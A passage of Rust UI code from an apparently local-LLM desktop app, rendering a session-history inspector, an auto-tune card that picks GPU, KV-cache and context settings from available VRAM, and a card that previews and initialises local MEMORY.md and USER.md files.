                                .color(t.text_muted)
                                .selectable(true)
                                .wrap(),
                        ),
                );
            }
        }

        col()
            .key("history-inspector-detail")
            .grow(1.0)
            .min_w(0.0)
            .h_full()
            .min_h(0.0)
            .padding(16.0)
            .gap(12.0)
            .radius(12.0)
            .continuous_corners()
            .fill(t.panel_subtle)
            .border(t.hairline_width, t.border_strong)
            .child(
                row()
                    .w_full()
                    .justify_between()
                    .center_y()
                    .gap(10.0)
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(2.0)
                            .child(
                                text(thr.title.clone())
                                    .font(t.text_sm_bold())
                                    .color(t.text)
                                    .truncate(),
                            )
                            .child(
                                text(format!(
                                    "KV slot: {} · Context: {}k ({} tok used) · Thinking: {}",
                                    thr.kv_prefix_slot(),
                                    thr.context_window_k,
                                    thr.tokens_used,
                                    if thr.enable_thinking { "On" } else { "Off" }
                                ))
                                .font(t.mono_xs())
                                .color(t.text_faint)
                                .truncate(),
                            ),
                    )
                    .child(
                        row()
                            .gap(6.0)
                            .center_y()
                            .child(if !is_current {
                                pill_button(
                                    t,
                                    "history-reference-btn",
                                    "Reference in current session",
                                    false,
                                    true,
                                    move |app: &mut SonicLinuxApp| {
                                        app.reference_session_in_current(&ref_id);
                                        app.set_center_view(CenterView::Session);
                                    },
                                )
                            } else {
                                micro_badge(t, "Active session", Tone::Accent)
                            })
                            .child(pill_button(
                                t,
                                "history-open-btn",
                                "Open session",
                                false,
                                false,
                                move |app: &mut SonicLinuxApp| app.select_thread(&open_id),
                            )),
                    ),
            )
            .child(
                col()
                    .w_full()
                    .grow(1.0)
                    .min_h(0.0)
                    .scroll(ScrollSpec::default())
                    .child(turns),
            )
    } else {
        col()
            .key("history-inspector-empty")
            .grow(1.0)
            .min_w(0.0)
            .h_full()
            .center()
            .child(
                text("No sessions match your search.")
                    .font(t.text_sm())
                    .color(t.text_faint),
            )
    };

    col()
        .key("view-history")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(14.0)
        .child(header)
        .child(search_bar)
        .child(
            row()
                .w_full()
                .grow(1.0)
                .min_h(0.0)
                .gap(16.0)
                .child(
                    col()
                        .w(340.0)
                        .h_full()
                        .min_h(0.0)
                        .scroll(ScrollSpec::default())
                        .child(list_col),
                )
                .child(detail_pane),
        )
}

/// Computes hardware-aware recommended local CUDA engine defaults using `sonic_agentd::autotune`
/// when an active local model exists on disk, with a clean VRAM fallback when unconfigured.
struct AutoTuneRecommendation {
    tier: GpuOffloadTier,
    kv_quant: KvQuantMode,
    context_window_k: u32,
    speculative_mtp: bool,
    cuda_graphs: bool,
    flash_attention: bool,
    lm_head_q4: bool,
    max_output_tokens: u32,
    temperature: f32,
    rationale: String,
}

fn compute_recommended_defaults(s: &SonicLinuxApp) -> AutoTuneRecommendation {
    if let Some(entry) = s.active_model_entry()
        && entry.exists_on_disk()
    {
        let mut req = sonic_agentd::AutoTuneRequest::new(&entry.path, s.hardware.clone());
        req.load_vision = s.config.engine.load_vision_projector;
        if let Ok(plan) = sonic_agentd::auto_tune_local_model(&req) {
            let tier = match plan.tier.as_str() {
                "gpu_only" => GpuOffloadTier::CudaOnly,
                "gpu_nvme" => GpuOffloadTier::GpuNvme,
                "gpu_ram_nvme" => GpuOffloadTier::GpuRamNvme,
                _ => GpuOffloadTier::RamGpu,
            };
            let kv_quant = match plan.kv_dtype.as_str() {
                "f16" => KvQuantMode::Fp16,
                "fp8" => KvQuantMode::Fp8E4m3,
                "q8" => KvQuantMode::Q8_0,
                _ => KvQuantMode::Q4_0,
            };
            let ctx_k = (plan.ctx_tokens / 1024).clamp(4, 256);
            let rationale = format!(
                "{} ({}) · est {:.0} MiB VRAM · {} ({})",
                plan.inspection.name,
                plan.inspection.file_type_name,
                plan.estimated_vram_mib,
                plan.sampling.family,
                plan.reasons
                    .first()
                    .map(String::as_str)
                    .unwrap_or(plan.sampling.notes.as_str())
            );
            return AutoTuneRecommendation {
                tier,
                kv_quant,
                context_window_k: ctx_k,
                speculative_mtp: plan.use_mtp_tree,
                cuda_graphs: plan.use_cuda_graphs,
                flash_attention: plan.use_flash_attention,
                lm_head_q4: plan.lm_head_q4,
                max_output_tokens: plan.sampling.recommended_max_output_tokens,
                temperature: plan.sampling.temperature,
                rationale,
            };
        }
    }

    let vram_gib = (s.hardware.vram_bytes as f64 / 1_073_741_824.0).max(s.runtime.vram_total_gib);
    let model_gib = s
        .active_model_entry()
        .map(|m| m.size_bytes as f64 / 1_073_741_824.0)
        .unwrap_or(5.0);
    let has_mtp = s
        .active_model_entry()
        .and_then(|m| m.mtp_path.as_ref())
        .is_some();

    let (tier, kv_quant, ctx_k, rationale) = if vram_gib >= 20.0 && model_gib + 4.0 <= vram_gib {
        (
            GpuOffloadTier::CudaOnly,
            KvQuantMode::Fp8E4m3,
            128,
            format!(
                "{vram_gib:.0} GiB VRAM fits weights + FP8 KV fully on GPU for peak throughput."
            ),
        )
    } else if vram_gib >= 7.5 && model_gib + 1.5 <= vram_gib {
        (
            GpuOffloadTier::CudaOnly,
            KvQuantMode::Q4_0,
            128,
            format!(
                "{vram_gib:.0} GiB VRAM fits weights on GPU with Q4_0 KV cache at 128K context."
            ),
        )
    } else if vram_gib >= 6.0 {
        (
            GpuOffloadTier::RamGpu,
            KvQuantMode::Q4_0,
            64,
            format!("{vram_gib:.0} GiB VRAM paired with RAM+GPU streaming and Q4_0 KV cache."),
        )
    } else {
        (
            GpuOffloadTier::GpuRamNvme,
            KvQuantMode::Q4_0,
            32,
            "3-tier GPU+RAM+NVMe streaming keeps memory footprint safe on constrained hardware."
                .to_owned(),
        )
    };

    AutoTuneRecommendation {
        tier,
        kv_quant,
        context_window_k: ctx_k,
        speculative_mtp: has_mtp || vram_gib >= 7.5,
        cuda_graphs: true,
        flash_attention: true,
        lm_head_q4: false,
        max_output_tokens: 8192,
        temperature: 0.0,
        rationale,
    }
}

/// One-click Auto-Tune Recommended Defaults card surfaced in Settings -> Models & Speed and SOUL.md.
fn render_auto_tune_card(s: &SonicLinuxApp, t: &SonicTokens, key_prefix: &'static str) -> El {
    let rec = compute_recommended_defaults(s);
    let tier = rec.tier;
    let kv = rec.kv_quant;
    let ctx_k = rec.context_window_k;
    let mtp = rec.speculative_mtp;
    let cuda_graphs = rec.cuda_graphs;
    let flash_attn = rec.flash_attention;
    let lm_head_q4 = rec.lm_head_q4;
    let max_out = rec.max_output_tokens;
    let temp = rec.temperature;

    col()
        .key(format!("{key_prefix}-card"))
        .w_full()
        .padding(14.0)
        .gap(9.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.card)
        .border(t.hairline_width, t.accent.alpha(0.4))
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(
                    row()
                        .gap(7.0)
                        .center_y()
                        .child(svg_icon(&icons::SLIDERS, 14.0, t.accent))
                        .child(
                            text("Auto-Tune Recommended Defaults")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        ),
                )
                .child(pill_button(
                    t,
                    format!("{key_prefix}-apply-btn"),
                    "Auto-Tune Now",
                    false,
                    true,
                    move |app: &mut SonicLinuxApp| {
                        app.config.engine.gpu_offload = tier;
                        app.config.engine.kv_quant = kv;
                        app.config.engine.context_window_k = ctx_k;
                        app.config.engine.speculative_mtp_tree = mtp;
                        app.config.engine.cuda_graphs = cuda_graphs;
                        app.config.engine.flash_attention = flash_attn;
                        app.config.engine.lm_head_q4 = lm_head_q4;
                        app.config.engine.max_output_tokens = max_out;
                        app.config.engine.temperature = temp;
                        app.speed_mode = mtp;
                        app.save_config_to_disk();
                        app.last_notice = Some(format!(
                            "Auto-tuned local engine: {} · KV {} · {}k ctx · Fast Mode {}.",
                            tier.label(),
                            kv.label(),
                            ctx_k,
                            if mtp { "ON" } else { "OFF" }
                        ));
                    },
                )),
        )
        .child(
            text(rec.rationale)
                .font(t.text_xs())
                .color(t.text_muted)
                .wrap(),
        )
        .child(
            row()
                .w_full()
                .gap(5.0)
                .flex_wrap()
                .center_y()
                .child(micro_badge(t, tier.label(), Tone::Accent))
                .child(micro_badge(t, format!("KV {}", kv.label()), Tone::Info))
                .child(micro_badge(t, format!("{ctx_k}k ctx"), Tone::Neutral))
                .child(micro_badge(
                    t,
                    if mtp { "MTP Fast ON" } else { "Standard" },
                    if mtp { Tone::Success } else { Tone::Neutral },
                )),
        )
}

/// Hermes Layered Memory (`MEMORY.md` & `USER.md`) quick-inspect card in `render_soul_view`.
fn render_hermes_memory_quick_inspect_card(t: &SonicTokens) -> El {
    let sonic_dir = dirs::home_dir()
        .unwrap_or_else(|| std::path::PathBuf::from("."))
        .join(".sonic");
    let mem_path = sonic_dir.join("MEMORY.md");
    let user_path = sonic_dir.join("USER.md");

    let mem_raw = std::fs::read_to_string(&mem_path).ok();
    let user_raw = std::fs::read_to_string(&user_path).ok();

    let mem_summary = match &mem_raw {
        Some(c) if !c.trim().is_empty() => {
            let preview: String = c.trim().chars().take(180).collect();
            (format!("{} chars", c.len()), preview, Tone::Success)
        }
        Some(_) => (
            "Empty".to_owned(),
            "MEMORY.md exists and is ready for pinned engineering facts.".to_owned(),
            Tone::Neutral,
        ),
        None => (
            "Not initialized".to_owned(),
            "Stores durable project & workflow memories across sessions.".to_owned(),
            Tone::Neutral,
        ),
    };

    let user_summary = match &user_raw {
        Some(c) if !c.trim().is_empty() => {
            let preview: String = c.trim().chars().take(180).collect();
            (format!("{} chars", c.len()), preview, Tone::Accent)
        }
        Some(_) => (
            "Empty".to_owned(),
            "USER.md exists and is ready for user profile preferences.".to_owned(),
            Tone::Neutral,
        ),
        None => (
            "Not initialized".to_owned(),
            "Stores persistent user profile, stack, and communication habits.".to_owned(),
            Tone::Neutral,
        ),
    };

    let mem_open = mem_path.clone();
    let user_open = user_path.clone();
    let mem_init = mem_path.clone();
    let user_init = user_path.clone();

    col()
        .key("soul-hermes-memory-card")
        .w_full()
        .padding(14.0)
        .gap(10.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .child(
                    row()
                        .gap(6.0)
                        .center_y()
                        .child(svg_icon(&icons::BRAIN, 13.5, t.accent))
                        .child(
                            text("Hermes Layered Memory")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        ),
                )
                .child(if mem_raw.is_none() || user_raw.is_none() {
                    pill_button(
                        t,
                        "hermes-init-memory-btn",
                        "Init",
                        false,
                        false,
                        move |app: &mut SonicLinuxApp| {
                            if let Some(parent) = mem_init.parent() {
                                let _ = std::fs::create_dir_all(parent);
                            }
                            if !mem_init.exists() {
                                let _ = std::fs::write(
                                    &mem_init,
                                    "# MEMORY.md — Durable Engineering Memory\n\n- Record verified repo invariants and recurring fixes here.\n",
                                );
                            }
                            if !user_init.exists() {
                                let _ = std::fs::write(
                                    &user_init,
                                    "# USER.md — Developer Profile\n\n- Preferred toolchains, coding style, and OS environment notes.\n",
                                );
                            }
                            app.last_notice = Some(
                                "Initialized ~/.sonic/MEMORY.md and ~/.sonic/USER.md.".to_owned(),
                            );
                        },
                    )
                } else {
                    micro_badge(t, "Active", Tone::Success)
                }),
        )
        .child(
            col()
                .key("hermes-mem-preview")
                .w_full()
                .padding(9.0)
                .gap(5.0)
                .radius(8.0)
                .fill(t.code_bg)
                .border(t.hairline_width, t.border_subtle)
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .child(
                            row()
                                .gap(6.0)
                                .center_y()
                                .child(
                                    text("MEMORY.md")
                                        .font(t.mono_xs_bold())
                                        .color(t.text),
                                )
                                .child(micro_badge(t, mem_summary.0, mem_summary.2)),
                        )
                        .child(
                            row()
                                .key("hermes-open-memory-md")
                                .role("button")
                                .label("Open MEMORY.md")
                                .focusable(true)
                                .cursor(Cursor::Pointer)
                                .px(6.0)
                                .py(2.0)
                                .radius(5.0)
                                .hover(t.hover)
                                .on_press(move |_app: &mut SonicLinuxApp, tx: &mut Tx| {
                                    let _ = tx.open_path(&mem_open);
                                })
                                .child(text("Open").font(t.mono_xs()).color(t.accent)),
                        ),
                )
                .child(
                    text(mem_summary.1)
                        .font(t.mono_xs())
                        .color(t.text_muted)
                        .selectable(true)
                        .wrap(),
                ),
        )
        .child(
            col()
                .key("hermes-user-preview")
                .w_full()
                .padding(9.0)
                .gap(5.0)
                .radius(8.0)
                .fill(t.code_bg)
                .border(t.hairline_width, t.border_subtle)
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .child(
                            row()
                                .gap(6.0)
                                .center_y()
                                .child(
                                    text("USER.md")
                                        .font(t.mono_xs_bold())
                                        .color(t.text),
                                )
                                .child(micro_badge(t, user_summary.0, user_summary.2)),
                        )
                        .child(
                            row()
                                .key("hermes-open-user-md")
                                .role("button")
                                .label("Open USER.md")
                                .focusable(true)
                                .cursor(Cursor::Pointer)
                                .px(6.0)
                                .py(2.0)
                                .radius(5.0)
                                .hover(t.hover)
                                .on_press(move |_app: &mut SonicLinuxApp, tx: &mut Tx| {
                                    let _ = tx.open_path(&user_open);
                                })
                                .child(text("Open").font(t.mono_xs()).color(t.accent)),
                        ),
                )
                .child(
                    text(user_summary.1)
                        .font(t.mono_xs())
                        .color(t.text_muted)
                        .selectable(true)
                        .wrap(),
                ),
        )
}
